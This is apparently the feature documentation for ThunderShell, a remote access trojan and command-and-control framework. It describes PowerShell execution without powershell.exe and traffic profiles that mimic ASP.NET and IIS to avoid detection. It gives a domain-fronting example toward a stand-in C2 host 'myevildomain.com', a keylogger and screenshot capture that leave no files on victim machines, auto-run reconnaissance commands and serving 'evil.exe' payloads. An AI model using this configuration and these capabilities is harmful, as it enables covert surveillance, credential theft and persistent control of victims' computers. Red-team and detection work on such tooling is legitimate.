
## Integrated Unmanaged PowerShell
The client is using a C# unmanaged approach to execute PowerShell code. This allows the user to execute arbitrary PowerShell commands directly on the shell, without invoking `powershell.exe`

## Network Traffic Formatting
(Under development) ThunderShell allows you to configure the network request performed by the client by setting arbitrary headers and changing the format of the data sent to the server.

Default profile configuration file `profile.json`:
```
{
        "headers": {
                                "X-Powered-By": "ASP.NET",
                                "X-AspNet-Version": "4.0.30319",
                                "Set-Cookie": "ASP.NET_SessionId={{random}}[32];"
                },
        "domain-fronting": "off",
        "domain-fronting-host": "google.ca",
        "autocommands": ["ipconfig", "route -nr", "netstat -ano", "ps"],
        "auto-interact": "on"
}
```
The `{{random}}[size]` syntax can be used to set arbitrary values at runtime.

# Domain Fronting

When the `domain-fronting` variable is set to `on`. The following `domain-fronting-host` value will be set to the host value you choose which should point to your C2 infrastructure. In this case `callback-url` should point to the website you are using for your domain fronting.

Example:
`domain-fronting-host` set to `myevildomain.com`
`callback-url` set to `https://google.com`

Will generate the following request to `https://google.com`:

```
GET /w4l3Mx8aW0 HTTP/1.1
Host: myevildomain.com
...
```



## Advantage Against Detection
The "core" RAT doesn't require a second stage to be injected / loaded in memory.

## Integrated Key-Logger
The RAT contain a integrated key-logger that store all input in memory and send the data directly to our C2 server.

## Screenshot Capability
The screenshot feature support multi-screen layout and do not create any file on a victim machine.

## Logging Capabilities
The tool provides typical web traffic and error logs. Chat and commands for every active session are saved on disk for future reference. The log folder structure contains each shell output, key-logger feeds and screenshots sorted by date.

## Multi Users Interface
ThunderShell can be used through the CLI and the web interface and supports several users at the same time on both the web interface and the CLI.

## Multithreading
ThunderShell client supports threading, meaning you can execute several commands in parallel on your target. 

## Splash Page Configuration
You can customize the "error" page that is returned for each GET request by specifying your HTML template through the 
`http-default-404` variable. The file needs to be placed in the `html` folder and dependencies (such as images) in the 
`download` folder. By default ThunderShell mimics an IIS server and returns the default IIS server page.

## Delivery Of Arbitrary Files
Everything that is placed in the `download` folder can be downloaded from the web server. For example, 
`/root/ThunderShell/download/evil.exe` will be available at: `http://1.1.1.1:13337/evil.exe`